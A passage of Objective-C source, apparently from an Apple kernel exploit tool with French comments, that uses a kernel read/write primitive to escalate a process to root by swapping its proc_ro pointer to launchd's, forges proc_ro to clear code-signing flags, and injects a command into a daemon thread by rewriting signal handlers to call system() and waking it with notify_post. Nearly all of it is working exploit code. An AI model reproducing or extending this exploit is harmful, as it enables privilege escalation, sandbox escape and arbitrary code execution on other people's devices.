                @"S42_DYLIB chemin=%@ present=%d commande=%@", dylibFull,
                ([[NSFileManager defaultManager]
                    fileExistsAtPath:dylibFull] ? 1 : 0), cmdPath]];
            NSError *werr = nil;
            BOOL wShort = [script writeToFile:scriptPath atomically:YES
                                      encoding:NSUTF8StringEncoding
                                         error:&werr];
            chmod(scriptPath.fileSystemRepresentation, 0755);
            [self writeRunLog:[NSString stringWithFormat:
                @"S42_SCRIPT ecrit=%d chemin=%@ commande=%@ octets=%lu "
                @"err=%@", wShort ? 1 : 0, scriptPath, cmdPath,
                (unsigned long)script.length,
                werr.localizedDescription ?: @"-"]];

            // ---------- 1) la cible ----------
            const char *pidEnv = getenv("KRW_TARGET_PID");
            const char *nameEnv = getenv("KRW_TARGET_NAME");
            int tpid = (trampUid0 || trampSelftest) ? getpid()
                : (pidEnv ? atoi(pidEnv)
                    : (getenv("KRW_SELFTEST") ? getpid() : 0));
            if (nameEnv && nameEnv[0]) {
                int cap = proc_listallpids(NULL, 0);
                if (cap <= 0) cap = 512;
                pid_t *pids = (pid_t *)malloc((size_t)cap *
                                                 sizeof(pid_t));
                int got = pids ? proc_listallpids(pids, cap *
                                                       (int)sizeof(pid_t))
                                : 0;
                int scanned = 0;
                for (int i = 0; i < got; i++) {
                    char nm[64];
                    memset(nm, 0, sizeof(nm));
                    if (proc_name(pids[i], nm, sizeof(nm)) <= 0) continue;
                    scanned++;
                    if (strcmp(nm, nameEnv) == 0) {
                        tpid = pids[i];
                        break;
                    }
                }
                if (pids) free(pids);
                [self writeRunLog:[NSString stringWithFormat:
                    @"S42_NOM nom=%s pid=%d cap=%d got=%d scanned=%d",
                    nameEnv, tpid, cap, got, scanned]];
            }
            const char *procEnv = getenv("KRW_TARGET_PROC");
            uint64_t dc = 0, dt = 0, dth = 0, dtro = 0, dcred = 0;
            uint64_t dp = 0;
            BOOL ok = NO;
            if (procEnv && procEnv[0]) {
                // l'adresse du proc est stable dans un boot : on la
                // reutilise, avec un controle de 8 octets (la tete de la
                // liste des uthread doit etre un pointeur noyau)
                dp = strtoull(procEnv, NULL, 0);
                ok = safe(dp);
                if (ok) {
                    uint64_t uthRaw = 0;
                    if (sR(dp + 0x90, &uthRaw, 8) != KRWStatusOK) {
                        ok = NO;
                    } else {
                        s42++;
                        uint64_t uth = dec39(uthRaw);
                        [self writeRunLog:[NSString stringWithFormat:
                            @"S42_PROC_ENV proc=%#llx uthlist=%#llx",
                            dp, uth]];
                        if (!safe(uth)) ok = NO;
                    }
                }
            }
            if (!ok && trampUid0 && safe(p)) {
                dp = p;
                ok = YES;
            }
            if (!ok) {
                ok = [self chainResolveFull:tpid c:&dc t:&dt p:&dp
                                      thread:&dth tro:&dtro
                                  credential:&dcred];
                s42 += 6;
            }
            [self writeRunLog:[NSString stringWithFormat:
                @"S42_TGT pid=%d ok=%d proc=%#llx sig=%d ops=%d", tpid,
                ok, dp, sig, s42]];

            // ---------- uid0 : swap proc_ro vers launchd ----------
            // v263: ucred est ZONE_RO, ecrire dedans echoue (v262 confirme).
            // Au lieu de patcher le ucred, on redirige proc+0x18 vers le
            // proc_ro de launchd (uid=0).  sWb fonctionne deja sur les
            // adresses proc (confirme par les ecritures sigact/sigmask).
            if (trampUid0 && ok && dp) {
                uint64_t myRoRaw = 0;
                sR(dp + 0x18, &myRoRaw, 8); s42++;

                [self writeRunLog:[NSString stringWithFormat:
                    @"S42_UID0_AVANT proc=%#llx my_proc_ro=%#llx "
                    @"launchd_proc_ro=%#llx uid=%u ops=%d",
                    dp, myRoRaw, launchdProcRo,
                    (unsigned int)getuid(), s42]];

                int wSwap = -99;
                [self writeRunLog:[NSString stringWithFormat:
                    @"S42_UID0_SWB_BEGIN target=%#llx value=%#llx "
                    @"cond=%d",
                    dp + 0x18, launchdProcRo,
                    (launchdProcRo && launchdProcRo != myRoRaw) ? 1 : 0]];
                if (launchdProcRo && launchdProcRo != myRoRaw) {
                    @try {
                        wSwap = sWb(dp + 0x18, launchdProcRo);
                    } @catch (NSException *e) {
                        wSwap = -42;
                        [self writeRunLog:[NSString stringWithFormat:
                            @"S42_UID0_SWB_EXC %@ %@",
                            e.name, e.reason]];
                    }
                    s42++;
                }
                [self writeRunLog:[NSString stringWithFormat:
                    @"S42_UID0_SWB_DONE swap=%d", wSwap]];

                uid_t nowUid  = getuid();
                uid_t nowEuid = geteuid();
                uid_t nowGid  = getgid();

                [self writeRunLog:[NSString stringWithFormat:
                    @"S42_UID0_APRES swap=%d getuid=%u geteuid=%u "
                    @"getgid=%u ops=%d",
                    wSwap, (unsigned int)nowUid, (unsigned int)nowEuid,
                    (unsigned int)nowGid, s42]];

                if (nowUid == 0 || nowEuid == 0) {
                    [self writeRunLog:@"S42_UID0_ROOT === ROOT ACHIEVED ==="];
                    const char *proofs[] = {
                        "/var/tmp/T_uid0",
                        "/private/var/mobile/T",
                        "/tmp/T_root",
                        NULL
                    };
                    for (int i = 0; proofs[i]; i++) {
                        int fd = open(proofs[i],
                                      O_WRONLY|O_CREAT|O_TRUNC, 0644);
                        int err = errno;
                        if (fd >= 0) {
                            char buf[256];
                            int n = snprintf(buf, sizeof(buf),
                                "=== TERMINUS ROOT ===\n"
                                "uid=%u euid=%u gid=%u pid=%d\n"
                                "path=%s\n",
                                (unsigned int)nowUid, (unsigned int)nowEuid,
                                (unsigned int)nowGid, getpid(), proofs[i]);
                            if (n > 0) write(fd, buf, (size_t)n);
                            close(fd);
                        }
                        int exists = access(proofs[i], F_OK) == 0;
                        [self writeRunLog:[NSString stringWithFormat:
                            @"S42_UID0_PROOF path=%s fd=%d errno=%d exists=%d",
                            proofs[i], fd, err, exists]];
                    }

                    int sock = socket(AF_INET, SOCK_STREAM, 0);
                    if (sock >= 0) {
                        struct sockaddr_in addr = {0};
                        addr.sin_family = AF_INET;
                        addr.sin_port = htons(2222);
                        addr.sin_addr.s_addr = INADDR_ANY;
                        int bnd = bind(sock, (struct sockaddr *)&addr,
                                       sizeof(addr));
                        [self writeRunLog:[NSString stringWithFormat:
                            @"S42_UID0_PORT2222 bind=%d errno=%d",
                            bnd, errno]];
                        close(sock);
                    }
                }

                if (nowUid != 0 && nowEuid != 0) {
                    sWb(dp + 0x18, myRoRaw); s42++;
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S42_UID0_RESTORE getuid=%u",
                        (unsigned int)getuid()]];
                }

                ok = NO;
            }

            // ---------- forge : contrefacon du proc_ro ----------
            // v249 : split forge into 2 runs to stay within ANE budget
            // forge-read  : find target + read proc_ro → outputs hex data
            //   Budget: 6 find + 1 ptr + 13 read = 20 high-level ops
            // forge-write : write catchmask + redirect (needs KRW_FORGE_DATA)
            //   Budget: 6 find + ~10 sWb + 1 sW + 1 verif = 18 ops
            // forge        : legacy single-run (kept but may exceed budget)
            // unforge      : restore original pointer
            if ((trampForge || trampForgeRead || trampForgeWrite
                 || trampUnforge) && ok && dp) {
                uint64_t catchBase = dp + 0x390;

                if ((trampForgeRead || trampForge) && !trampForgeWrite) {
                    uint64_t proRoRaw = 0;
                    KRWStatus rRo = sR(dp + 0x18, &proRoRaw, 8); s42++;
                    uint64_t proRo = (rRo == KRWStatusOK) ? dec39(proRoRaw) : 0;

                    [self writeRunLog:[NSString stringWithFormat:
                        @"S42_FORGE_PTR brut=%#llx decode=%#llx "
                        @"pac=%d proc=%#llx ops=%d",
                        proRoRaw, proRo,
                        (proRoRaw != proRo) ? 1 : 0, dp, s42]];

                    if (safe(proRo)) {
                        uint8_t proBuf[0x68];
                        memset(proBuf, 0, sizeof(proBuf));
                        for (unsigned qi = 0; qi < 13; qi++) {
                            uint64_t qv = 0;
                            if (sR(proRo + qi * 8, &qv, 8) == KRWStatusOK) {
                                memcpy(proBuf + qi * 8, &qv, 8);
                            }
                            s42++;
                        }

                        uint32_t oldFlags = 0;
                        memcpy(&oldFlags, proBuf + 0x24, 4);
                        uint32_t newFlags = oldFlags
                            & ~(0x2000U | 0x1000U | 0x10U);
                        memcpy(proBuf + 0x24, &newFlags, 4);

                        NSMutableString *hex =
                            [NSMutableString stringWithCapacity:0x68*2];
                        for (int i = 0; i < 0x68; i++)
                            [hex appendFormat:@"%02x", proBuf[i]];

                        [self writeRunLog:[NSString stringWithFormat:
                            @"S42_FORGE_READ csflags_old=%#x csflags_new=%#x "
                            @"proc=%#llx proc_ro_raw=%#llx catch=%#llx "
                            @"data=%@ ops=%d",
                            oldFlags, newFlags, dp, proRoRaw, catchBase,
                            hex, s42]];
                    }
                }

                if (trampForgeWrite || trampForge) {
                    const char *dataEnv = getenv("KRW_FORGE_DATA");
                    uint8_t proBuf[0x68];
                    memset(proBuf, 0, sizeof(proBuf));
                    BOOL haveData = NO;

                    if (dataEnv && strlen(dataEnv) >= 0x68 * 2) {
                        for (int i = 0; i < 0x68; i++) {
                            unsigned byte = 0;
                            char tmp[3] = {dataEnv[i*2], dataEnv[i*2+1], 0};
                            sscanf(tmp, "%02x", &byte);
                            proBuf[i] = (uint8_t)byte;
                        }
                        haveData = YES;
                    }

                    if (haveData) {
                        int wCount = 0;
                        for (unsigned wi = 0; wi < 13; wi++) {
                            uint64_t desired = 0;
                            memcpy(&desired, proBuf + wi * 8, 8);
                            if (desired == 0) continue;
                            int wrc = sWb(catchBase + wi * 8, desired);
                            s42++;
                            wCount++;
                            if (wrc != KRWStatusOK) {
                                [self writeRunLog:[NSString stringWithFormat:
                                    @"S42_FORGE_WR_FAIL qi=%u addr=%#llx "
                                    @"val=%#llx rc=%d",
                                    wi, catchBase + wi*8, desired, wrc]];
                            }
                        }

                        [self writeRunLog:[NSString stringWithFormat:
                            @"S42_FORGE_COPIE ecrit=%d catch=%#llx ops=%d",
                            wCount, catchBase, s42]];

                        // v250: verify catchmask writes landed (read back)
                        uint64_t verQ0 = 0;
                        sR(catchBase, &verQ0, 8); s42++;
                        [self writeRunLog:[NSString stringWithFormat:
                            @"S42_FORGE_VERIFY q0_wrote=%#llx q0_read=%#llx "
                            @"match=%d ops=%d",
                            *(uint64_t *)proBuf, verQ0,
                            (verQ0 == *(uint64_t *)proBuf) ? 1 : 0, s42]];

                        BOOL skipRedir = (getenv("KRW_NO_REDIR") != NULL);

                        if (!skipRedir) {
                            [self writeRunLog:@"S42_FORGE_REDIR_BEGIN"];
                            int wRedir = sW(dp + 0x18, catchBase);
                            s42++;
                            [self writeRunLog:[NSString stringWithFormat:
                                @"S42_FORGE_REDIR_WRITE rc=%d ops=%d",
                                wRedir, s42]];

                            krw_transport_quiesce(3000);

                            uint64_t check = 0;
                            sR(dp + 0x18, &check, 8); s42++;
                            uint64_t checkDec = dec39(check);

                            [self writeRunLog:[NSString stringWithFormat:
                                @"S42_FORGE_REDIR cible=%#llx "
                                @"relu=%#llx dec=%#llx ok=%d ops=%d",
                                catchBase, check, checkDec,
                                (checkDec == catchBase) ? 1 : 0, s42]];
                        } else {
                            [self writeRunLog:[NSString stringWithFormat:
                                @"S42_FORGE_NOREDIR catch=%#llx "
                                @"proc_ro=%#llx ops=%d (redirect skipped)",
                                catchBase, dp + 0x18, s42]];
                        }
                    } else if (trampForgeWrite) {
                        [self writeRunLog:@"S42_FORGE_WRITE SKIP: "
                            @"KRW_FORGE_DATA absent ou invalide"];
                    }
                }

                if (trampUnforge) {
                    const char *origEnv = getenv("KRW_ORIG_PROC_RO");
                    if (origEnv && origEnv[0]) {
                        uint64_t origRaw = strtoull(origEnv, NULL, 0);
                        int wRest = sW(dp + 0x18, origRaw);
                        (void)wRest;
                        s42++;
                        krw_transport_quiesce(3000);
                        uint64_t check = 0;
                        sR(dp + 0x18, &check, 8); s42++;
                        [self writeRunLog:[NSString stringWithFormat:
                            @"S42_UNFORGE ecrit=%#llx relu=%#llx "
                            @"ok=%d ops=%d",
                            origRaw, check,
                            (check == origRaw) ? 1 : 0, s42]];
                    } else {
                        [self writeRunLog:
                            @"S42_UNFORGE SKIP: KRW_ORIG_PROC_RO absent"];
                    }
                }

                ok = NO;
            }

            // ---------- 2) le fil kevent64 ----------
            // notifyd a deux fils : le premier dans sigsuspend (410), le
            // second dans kevent64 (368).  On prend le second et on verifie
            // son etat ET son appel systeme.
            // ---------- 2) le premier fil eligible ----------
            // On essaie le premier fil de la liste, puis le second.  Un fil
            // eligible est en attente (etat 0x01) et pas en cours d'execution
            // (0x04), et son appel systeme n'est pas sigsuspend (410).
            // v242 : KRW_FIL choisit l'indice du fil (0, 1, 2).  Sans
            // variable, on garde la preference pour la file de travail
            // (368).  Choisir le fil par indice economise 6 operations
            // ANE : le budget est de ~41 par run.
            const char *filEnv = getenv("KRW_FIL");
            // v244 : KRW_SYSCALL prefere un appel systeme donne (3 = read
            // pour le fil d'auto-test).
            const char *sysEnv = getenv("KRW_SYSCALL");
            int sysPref = sysEnv ? atoi(sysEnv) : -1;
            int filPref = filEnv ? atoi(filEnv) : -1;
            uint64_t bU = 0, bTh = 0, bSaved = 0;
            uint32_t bState = 0;
            int bSys = -999;
            if (ok && dp && safe(dp)) {
                uint64_t cand[3];
                memset(cand, 0, sizeof(cand));
                uint64_t headRaw = 0;
                if (sR(dp + uhead, &headRaw, 8) == KRWStatusOK) {
                    s42++;
                    cand[0] = dec39(headRaw);
                    uint64_t nxRaw = 0;
                    if (safe(cand[0]) && cand[0] != 0 &&
                        sR(cand[0] + 0x118, &nxRaw, 8) == KRWStatusOK) {
                        s42++;
                        cand[1] = dec39(nxRaw);
                    // v240 : un troisieme fil, pour les daemons qui en
                    // ont plus de deux (fseventsd en a au moins trois).
                    uint64_t nx2 = 0;
                    if (safe(cand[1]) && cand[1] != 0 &&
                        sR(cand[1] + 0x118, &nx2, 8) == KRWStatusOK) {
                        s42++;
                        cand[2] = dec39(nx2);
                    }
                    }
                }
                [self writeRunLog:[NSString stringWithFormat:
                    @"S42_FILS u0=%#llx u1=%#llx u2=%#llx ops=%d",
                    cand[0], cand[1], cand[2], s42]];
                for (int c = 0; c < 3; c++) {
                    uint64_t u = cand[c];
                    if (filPref >= 0 && c != filPref) continue;
                    if (!safe(u) || u == 0) continue;
                    uint64_t th = u - 0x5d0;
                    // l'etat du fil, avec reessais : un daemon tres
                    // sollicite se reveille souvent (0x4 = en cours)
                    uint32_t stRaw = 0;
                    uint32_t st = 0;
                    for (int t = 0; t < 5; t++) {
                        if (sR(th + 0x1f0, &stRaw, 4) == KRWStatusOK) {
                            s42++;
                            st = stRaw;
                            if ((st & 0x01) != 0 && (st & 0x04) == 0) {
                                break;
                            }
                        }
                        usleep(200000);
                    }
                    if ((st & 0x01) == 0 || (st & 0x04) != 0) continue;
                    // le pointeur d'etat sauvegarde
                    uint64_t svRaw = 0;
                    if (sR(th + 0x108, &svRaw, 8) != KRWStatusOK) {
                        continue;
                    }
                    s42++;
                    uint64_t sv = dec39(svRaw);
                    if (!safe(sv)) continue;
                    // le pc sauvegarde, puis le numero d'appel systeme :
                    // la lecture de NOTRE memoire est gratuite (le cache
                    // partage est a la meme adresse dans les deux processus)
                    uint64_t pc = 0;
                    if (sR(sv + 0x108, &pc, 8) != KRWStatusOK) continue;
                    s42++;
                    pc &= 0x7fffffffffULL;
                    int sysno = -999;
                    uint64_t w = 0;
                    vm_size_t got = 0;
                    if (pc > 16 &&
                        vm_read_overwrite(mach_task_self(),
                            (vm_address_t)(pc - 8), 8, (vm_offset_t)&w,
                            &got) == KERN_SUCCESS) {
                        uint32_t w0 = (uint32_t)(w & 0xffffffffULL);
                        uint32_t w1 =
                            (uint32_t)((w >> 32) & 0xffffffffULL);
                        if (w1 == 0xd4001001U) {
                            if ((w0 & 0xffe0001f) == 0xd2800010) {
                                sysno = (int)((w0 >> 5) & 0xffff);
                            } else if ((w0 & 0xffe0001f) == 0x92800010) {
                                sysno = -(((int)((w0 >> 5) & 0xffff)) + 1);
                            } else {
                                sysno = -1;
                            }
                        } else {
                            sysno = -2;
                        }
                    }
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S42_FIL n=%d u=%#llx th=%#llx etat=%#x "
                        @"saved=%#llx syscall=%d ops=%d", c, u, th, st,
                        sv, sysno, s42]];
                    // v239 : le nom de la fonction dans laquelle le fil
                    // est bloque.  Le pc est dans le cache partage, a la
                    // meme adresse ici et dans la cible : dladdr le
                    // resout sans aucune operation ANE.
                    {
                        Dl_info dli;
                        memset(&dli, 0, sizeof(dli));
                        if (pc > 0x1000 &&
                            dladdr((void *)(uintptr_t)pc, &dli)) {
                            [self writeRunLog:[NSString stringWithFormat:
                                @"S42_SYM n=%d pc=%#llx sym=%s", c, pc,
                                dli.dli_sname ? dli.dli_sname :
                                "(anonyme)"]];
                        }
                    }
                    // v240 : on prefere un fil dans kevent64 (368), dont
                    // le reveil se commande ; a defaut, le premier
                    // fil eligible.
                    if (bU != 0 && sysno != 368) continue;
                    if (bU != 0 && sysno == 368 && bSys == 368) continue;
                    if (sysPref >= 0 && sysno != sysPref) continue;
                    if (sysno == 410 || sysno == -999) continue;
                    bU = u;
                    bTh = th;
                    bSaved = sv;
                    bState = st;
                    bSys = sysno;
                }
            }
            BOOL canInject = (bU != 0 && safe(bSaved) &&
                              (bState & 0x01) != 0 && (bState & 0x04) == 0 &&
                              bSys != 410 && bSys != -999);
            if (!canInject) {
                [self writeRunLog:@"S42_REJET aucun fil eligible"];
            }
            // ---------- 2bis) les signaux ----------
            // v242 : le niveau PROCESSUS, que notre code ne touchait jamais.
            // La reference du fork ecrit p_sigignore &= ~bit,
            // p_sigmask &= ~bit et p_sigcatch |= bit avant d'injecter.
            // Mesure du run v241 bis : bit en attente, AST consomme, masque
            // du fil retabli -> le noyau a traite l'AST sans livrer.
            uint64_t w548 = 0, w550 = 0;
            uint32_t pMask = 0, pIgnore = 0, pCatch = 0, pSiglist = 0;
            uint64_t sigWord = 0, maskWord = 0;
            uint32_t thMask = 0;
            int sigEssais = 0, sigPasse = -1;
            uint64_t bX4 = 0;
            // v254 : en selftest, on saute TOUTES les lectures signal/masque
            // et on force sig=27. Economise ~12 ops ANE.
            if (trampSelftest) {
                sig = 27;
                bit = 1U << 26;
                bitw = ((uint64_t)bit) << 32;
                sigPasse = 0;
                // v257 : enregistrer SIGPROF en espace utilisateur AVANT les
                // ecritures ANE. Le noyau met a jour p_sigcatch, ps_sigact,
                // ps_trampact et p_sigignore lui-meme — pas besoin de DMA.
                struct sigaction sa;
                memset(&sa, 0, sizeof(sa));
                sa.sa_sigaction = (void (*)(int, siginfo_t *, void *))
                    selftest_probe_v248;
                sa.sa_flags = SA_SIGINFO;
                sigemptyset(&sa.sa_mask);
                int saRet = sigaction(SIGPROF, &sa, NULL);
                // lire sigWord pour la rafale
                if (canInject) {
                    sR(bU + 0xf0, &sigWord, 8);
                    s42++;
                }
                [self writeRunLog:[NSString stringWithFormat:
                    @"S42_SELFTEST_SIGACTION sa=%d sig=%d ops=%d",
                    saRet, sig, s42]];
            } else {
            if (ok && dp && safe(dp)) {
                if (sR(dp + 0x548, &w548, 8) == KRWStatusOK) s42++;
                if (sR(dp + 0x550, &w550, 8) == KRWStatusOK) s42++;
                pMask = (uint32_t)(w548 & 0xffffffffULL);
                pIgnore = (uint32_t)((w548 >> 32) & 0xffffffffULL);
                pCatch = (uint32_t)(w550 & 0xffffffffULL);
                pSiglist = (uint32_t)((w550 >> 32) & 0xffffffffULL);
                [self writeRunLog:[NSString stringWithFormat:
                    @"S42_SIG mask=%#x ignore=%#x catch=%#x siglist=%#x "
                    @"ops=%d", pMask, pIgnore, pCatch, pSiglist, s42]];
            }
            if (canInject) {
                if (sR(bU + 0xf0, &sigWord, 8) == KRWStatusOK) s42++;
                if (sR(bU + 0xf8, &maskWord, 8) == KRWStatusOK) s42++;
                thMask = (uint32_t)((maskWord >> 32) & 0xffffffffULL);
            }
            static const int kCand[] = {
                29, 28, 27, 26, 25, 24, 30, 31, 13, 5, 4, 8, 10, 11, 12, 7
            };
            if (canInject) {
                for (int passe = 0; passe < 2 && sigPasse < 0; passe++) {
                    for (unsigned i = 0; i < sizeof(kCand) / sizeof(kCand[0]);
                         i++) {
                        int s = kCand[i];
                        uint32_t b = 1U << (s - 1);
                        if (pIgnore & b) continue;
                        if (pCatch & b) continue;
                        if (passe == 0 && (thMask & b)) continue;
                        uint64_t a = 0, t = 0;
                        if (sR(dp + 0x190 + (uint64_t)s * 8, &a, 8) !=
                            KRWStatusOK) continue;
                        if (sR(dp + 0x190 + 0x100 + (uint64_t)s * 8, &t, 8) !=
                            KRWStatusOK) continue;
                        s42 += 2;
                        sigEssais++;
                        if (a != 0 || t != 0) continue;
                        sig = s;
                        bit = b;
                        bitw = ((uint64_t)b) << 32;
                        sigPasse = passe;
                        break;
                    }
                }
                [self writeRunLog:[NSString stringWithFormat:
                    @"S42_SIG_CHOIX sig=%d bit=%#x essais=%d passe=%d "
                    @"masque_fil=%#x ops=%d", sig, bit, sigEssais, sigPasse,
                    thMask, s42]];
                if (sigPasse < 0) {
                    [self writeRunLog:@"S42_REJET aucun signal libre"];
                    canInject = NO;
                }
            }
            if (canInject) {
                if (sR(bSaved + 0x28, &bX4, 8) == KRWStatusOK) {
                    s42++;
                }
                bX4 &= 0x7fffffffffULL;
                [self writeRunLog:[NSString stringWithFormat:
                    @"S42_DELAI x4=%#llx (%@) ops=%d", bX4,
                    (bX4 != 0) ? @"delai non nul" : @"attente infinie",
                    s42]];
            }
            } // end !trampSelftest

            // ---------- 3) le cadre ----------
            uint64_t bSp = 0, bNeon = 0, bAst = 0;
            uint64_t frameSP = 0, payloadAddr = 0;
            if (canInject) {
                if (sR(bSaved + 0x100, &bSp, 8) != KRWStatusOK) {
                    canInject = NO;
                } else {
                    s42++;
                }
                uint64_t neonRaw = 0;
                if (sR(bTh + 0x118, &neonRaw, 8) != KRWStatusOK) {
                    canInject = NO;
                } else {
                    s42++;
                    bNeon = dec39(neonRaw);
                }
                if (sR(bTh + 0x430, &bAst, 8) != KRWStatusOK) {
                    canInject = NO;
                } else {
                    s42++;
                }
                bSp &= 0x7fffffffffULL;
                [self writeRunLog:[NSString stringWithFormat:
                    @"S42_CADRE sp=%#llx neon=%#llx ast=%#llx ops=%d",
                    bSp, bNeon, bAst, s42]];
                if (canInject && safe(bNeon) && (bNeon & 0xf) == 0 &&
                    bSp > 0x10000) {
                    frameSP = (bSp - 0x3d0 - 0x80) & ~0xfULL;
                    // v243 : la fenetre x[18..28] du contexte sauvegarde
                    // atterrit en mcontext + 18*8 = frameSP + 0x130
                    // (mcontext est a frameSP + 0xa0, mesure du fork).
                    // v256 : la charge va dans x9 (registre scratch), PAS x18
                    // (registre JOP).  Apres sigreturn, x9 = poubelle (inoffensif)
                    // et x18..x28 gardent leur valeur d'origine -> pas de crash.
                    // v261: payload via neon state (v1), offsets mesures.
                    // mctx = frameSP + 0xa0 (mesure du fork).
                    // neon v0 = mctx + 0x110 = frameSP + 0x1b0
                    // neon v1 = frameSP + 0x1c0  (confirme par commentaire l.2275)
                    payloadAddr = frameSP + 0x1c0;
                } else {
                    [self writeRunLog:@"S42_REJET cadre invalide"];
                    canInject = NO;
                }
            }

            // ---------- 4) la charge utile du run precedent ----------
            // La chaine est-elle encore dans l'etat NEON ?  Si oui, le fil ne
            // s'est pas reveille depuis le dernier run.
            uint64_t actAddr = dp + 0x190 + (uint64_t)sig * 8;
            uint64_t trampAddr = dp + 0x190 + 0x100 + (uint64_t)sig * 8;
            void *sy = trampSelftest
                ? (void *)&selftest_probe_v248
                : dlsym(RTLD_DEFAULT, trampName);
            uint64_t systemAddr =
                ((uint64_t)(uintptr_t)sy) & 0x7fffffffffULL;
            // v252 : en selftest, on saute les lectures VIVANT et q0/q1
            // pour economiser 3 ops ANE (budget=42, marge critique)
            if (canInject && !trampSelftest) {
                uint64_t svNow = 0;
                if (sR(bTh + 0x108, &svNow, 8) != KRWStatusOK ||
                    dec39(svNow) != bSaved) {
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S42_VIVANT non (saved=%#llx maintenant=%#llx) "
                        @"-> abandon", bSaved, dec39(svNow)]];
                    canInject = NO;
                } else {
                    s42++;
                }
            }
            // v244 : un trampoline introuvable (dlsym NULL) ferait sauter
            // le fil a l'adresse 0 : on refuse d'armer.
            if (sy == NULL) {
                [self writeRunLog:[NSString stringWithFormat:
                    @"S42_REJET trampoline %s introuvable", trampName]];
                canInject = NO;
            }
            uint64_t q0 = 0, q1 = 0;
            if (canInject && !trampSelftest) {
                if (sR(bSaved + 0x50, &q0, 8) == KRWStatusOK) s42++;
                if (sR(bSaved + 0x58, &q1, 8) == KRWStatusOK) s42++;
                // « id>/var/tmp/T » : q0 = 2f7261762f3e6469,
                //                     q1 = 000000542f706d74
                char exp[16];
                memset(exp, 0, sizeof(exp));
                size_t nExp = (strlen(cmdPath.fileSystemRepresentation) < 16)
                    ? strlen(cmdPath.fileSystemRepresentation) : 16;
                memcpy(exp, cmdPath.fileSystemRepresentation, nExp);
                uint64_t expQ0 = 0, expQ1 = 0;
                memcpy(&expQ0, exp, 8);
                memcpy(&expQ1, exp + 8, 8);
                int intact = (q0 == expQ0 && q1 == expQ1) ? 1 : 0;
                [self writeRunLog:[NSString stringWithFormat:
                    @"S42_VERIF siglist=%#x sigmask=%#x ast=%#llx q0=%#llx "
                    @"q1=%#llx intact=%d charge=%#llx system=%#llx ops=%d",
                    (uint32_t)((sigWord >> 32) & 0xffffffffULL), thMask,
                    bAst, q0, q1, intact, payloadAddr, systemAddr, s42]];
            }

            // ---------- 4c) charge utile coherente (sW) ----------
            // v255: le sW (quiesce+retry) assure la coherence CPU-DMA
            // pour la charge utile.  Il DOIT tourner AVANT les champs
            // permanents (step 5) : le quiesce draine la session ANE et
            // annulerait des sWb en vol.
            static const char kV248Mark[] = "V248_OFFSET_OK!";
            const char *cmd = trampSelftest
                ? kV248Mark : cmdPath.fileSystemRepresentation;
            size_t cmdLen = strlen(cmd);
            int nq = (int)((cmdLen + 1 + 7) / 8);
            if (trampExit) { nq = 0; nCopies = 0; }
            else if (trampSelftest) { nq = 2; nCopies = 1; }
            else if (nq > 9) nq = 9;
            uint64_t payload[32];
            memset(payload, 0, sizeof(payload));
            for (int c = 0; c < nCopies; c++) {
                memcpy(payload + c * nq, cmd, cmdLen);
            }
            int total = nq * nCopies;
            int wP = 0;
            if (canInject && total > 0) {
                for (int k = 0; k < total; k++) {
                    if (sW(bNeon + 0x10 + (uint64_t)k * 8,
                           payload[k]) == KRWStatusOK) {
                        wP++;
                    }
                }
                s42 += total;
            }
            [self writeRunLog:[NSString stringWithFormat:
                @"S42_PAYLOAD charge=%d/%d q=%d q0=%#llx "
                @"q1=%#llx ops=%d",
                wP, total, nq, payload[0], payload[1], s42]];

            // ---------- 5) les champs permanents ----------
            // sWb uniquement : aucun quiesce entre elles et les triggers.
            int wProc = 0, wTramp = -1, wAct = -1, wMasq = -1;
            if (canInject && !trampSelftest) {
                uint64_t n548 = 0, n550 = 0;
                n548 = (uint64_t)(pMask & ~bit) |
                                ((uint64_t)(pIgnore & ~bit) << 32);
                n550 = (uint64_t)(pCatch | bit) |
                                ((uint64_t)pSiglist << 32);
                if (sWb(dp + 0x548, n548) == KRWStatusOK) wProc++;
                if (sWb(dp + 0x550, n550) == KRWStatusOK) wProc++;
                s42 += 2;
                wTramp = sWb(trampAddr, systemAddr);
                wAct = sWb(actAddr, trampExit ? 42ULL : payloadAddr);
                s42 += 2;
                if ((thMask & bit) != 0) {
                    wMasq = sWb(bU + 0xf8, maskWord & ~bitw);
                    s42++;
                } else {
                    wMasq = KRWStatusOK;
                }
            } else if (canInject && trampSelftest) {
                wProc = 2; wTramp = 0; wAct = 0; wMasq = 0;
            }
            [self writeRunLog:[NSString stringWithFormat:
                @"S42_CHAMPS proc=%d/2 tramp=%d act=%d masque=%d "
                @"selftest=%d ops=%d", wProc, wTramp, wAct,
                wMasq, trampSelftest ? 1 : 0, s42]];
            if (wProc < 2 || wTramp != KRWStatusOK ||
                wAct != KRWStatusOK || wMasq != KRWStatusOK) {
                canInject = NO;
            }

            // ---------- 6) les declencheurs ----------
            // v255: la charge utile est deja ecrite (step 4c, sW coherent).
            // Ici on ne pose que le bit siglist et le AST, via sWb (rapide,
            // pas de quiesce — le template F2-B est charge depuis le sW).
            int wS = -1, wA = -1;
            if (canInject) {
                wS = sWb(bU + 0xf0, sigWord | bitw);
                wA = sWb(bTh + 0x430, bAst | (astBSD << 32));
                s42 += 2;
                [self writeRunLog:[NSString stringWithFormat:
                    @"S42_RAFALE charge=%d/%d copies=%d q=%d sig=%d ast=%d "
                    @"q0=%#llx q1=%#llx adresse=%#llx trampoline=%s ops=%d",
                    wP, total, nCopies, nq, wS, wA, payload[0], payload[1],
                    payloadAddr, trampName, s42]];
                // v243 : le reveil deterministe.  notifyd se reveille sur un
                // notify_post : la livraison arrive alors juste apres le
                // declencheur, donc la charge utile est intacte.  (Le fork
                // fait la meme chose, sauf pour fseventsd qui n'ecoute pas
                // les notifications.)
                uint32_t nPost = notify_post("com.apple.Terminus.wake");
                nPost |= notify_post("com.apple.system.powerstate");
                [self writeRunLog:[NSString stringWithFormat:
                    @"S42_REVEIL notify_post=%u", nPost]];
                // v244 : en auto-test, le reveil est notre ecriture dans
                // le tube : le fil d'auto-test se reveille de read().
                if ((getenv("KRW_SELFTEST") || trampSelftest) &&
                    sPipe[1] >= 0) {
                    ssize_t nw = write(sPipe[1], "x", 1);
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S44_REVEIL tube=%zd", nw]];
                }
                if (wP < total || wS != KRWStatusOK || wA != KRWStatusOK) {
                    [self writeRunLog:@"S42_RAFALE_INCOMPLETE"];
                    canInject = NO;
                }
            }

            // ---------- 7) l'attente ----------
            // La preuve est un access() dans NOTRE processus : gratuit, on la
